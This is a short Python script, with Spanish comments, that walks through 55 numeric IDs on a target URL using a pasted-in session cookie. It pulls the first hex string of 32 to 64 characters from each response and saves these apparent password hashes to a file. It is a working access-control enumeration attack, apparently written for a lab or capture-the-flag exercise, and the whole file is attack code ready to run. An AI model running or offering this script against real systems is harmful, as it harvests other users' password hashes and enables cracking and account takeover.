import requests
import re
#Pone la url aca
url_base = "IP"
archivo_salida = "hashes_extraidos.txt"

patron_hash = re.compile(r'[a-fA-F0-9]{32,64}')

print("[+] Extrayendo hash...")

with open(archivo_salida, "w") as archivo:
    
    # iterar los 55
    for i in range(1, 56):
        url_objetivo = f"{url_base}{i}"
        
        try:
            #Pone tu cookie aqui en los ''
            cookies = {'session': ''}
            respuesta = requests.get(url_objetivo, cookies=cookies)
            
            if respuesta.status_code == 200:
                matches = patron_hash.findall(respuesta.text)
                
                if matches:
                    hash_encontrado = matches[0]
                    print(f"[+] ID {i}: ¡Hash capturado! -> {hash_encontrado}")
                    archivo.write(f"ID {i}:{hash_encontrado}\n")
                else:
                    print(f"[-] ID {i}: Página cargada, pero no se encontró ningún hash.")
            else:
                print(f"[!] ID {i}: Código de error HTTP {respuesta.status_code}")
                
        except requests.exceptions.RequestException as e:
            print(f"[x] Error de conexión al intentar el ID {i}: {e}")

print(f"\n[*] Hashes encontrados: '{archivo_salida}'.")